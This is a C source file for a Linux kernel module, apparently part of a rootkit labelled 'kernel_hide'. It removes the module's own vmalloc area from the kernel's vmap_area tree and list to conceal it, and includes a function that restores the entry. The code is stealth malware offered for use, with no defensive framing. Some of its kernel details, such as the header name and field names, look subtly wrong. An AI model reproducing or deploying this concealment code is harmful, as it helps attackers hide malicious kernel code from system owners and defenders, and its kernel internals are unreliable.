#include "hide_module.h"
#include <linux/vmap.h>

static struct vmap_area *saved_vmap_area = NULL;
static struct rb_node *saved_rb_node = NULL;
static struct list_head *saved_list_prev = NULL;
static struct list_head *saved_list_next = NULL;
static bool vmalloc_hidden = false;

struct vmap_area *find_vmap_area(unsigned long addr)
{
    struct vmap_area *va;
    struct rb_node *n;
    
    if (!vmap_area_root.rb_node)
        return NULL;
    
    n = vmap_area_root.rb_node;
    while (n) {
        va = rb_entry(n, struct vmap_area, rb_node);
        if (addr < va->va_start)
            n = n->rb_left;
        else if (addr >= va->va_end)
            n = n->rb_right;
        else
            return va;
    }
    
    return NULL;
}

int remove_vmap_area(struct vmap_area *va)
{
    if (!va)
        return -EINVAL;
    
    if (!RB_EMPTY_NODE(&va->rb_node)) {
        rb_erase(&va->rb_node, &vmap_area_root);
        RB_CLEAR_NODE(&va->rb_node);
    }
    
    if (!list_empty(&va->list)) {
        list_del_init(&va->list);
    }
    
    return 0;
}

int hide_module_vmalloc(void)
{
    struct module *mod = this_module_ptr;
    struct module_layout *layout;
    unsigned long base_addr;
    struct vmap_area *va;
    
    if (!mod || vmalloc_hidden)
        return 0;
    
    layout = &mod->core_layout;
    if (!layout || !layout->base)
        return -EINVAL;
    
    base_addr = (unsigned long)layout->base;
    va = find_vmap_area(base_addr);
    
    if (!va) {
        pr_warn("kernel_hide: Could not find vmap_area for module base %lx\n", base_addr);
        return -ENOENT;
    }
    
    saved_vmap_area = va;
    saved_rb_node = va->rb_node.rb_parent;
    saved_list_prev = va->list.prev;
    saved_list_next = va->list.next;
    
    remove_vmap_area(va);
    
    vmalloc_hidden = true;
    pr_info("kernel_hide: Module vmap_area removed from vmap_area_list and vmap_area_root\n");
    
    return 0;
}

void restore_module_vmalloc(void)
{
    struct vmap_area *va = saved_vmap_area;
    
    if (!va || !vmalloc_hidden)
        return;
    
    if (saved_list_prev && saved_list_next) {
        list_add(&va->list, saved_list_prev);
    }
    
    if (saved_rb_node) {
        struct rb_node **p = &vmap_area_root.rb_node;
        struct rb_node *parent = NULL;
        
        while (*p) {
            struct vmap_area *tmp = rb_entry(*p, struct vmap_area, rb_node);
            parent = *p;
            if (va->va_start < tmp->va_start)
                p = &(*p)->rb_left;
            else
                p = &(*p)->rb_right;
        }
        
        rb_link_node(&va->rb_node, parent, p);
        rb_insert_color(&va->rb_node, &vmap_area_root);
    }
    
    vmalloc_hidden = false;
    pr_info("kernel_hide: Module vmap_area restored\n");
}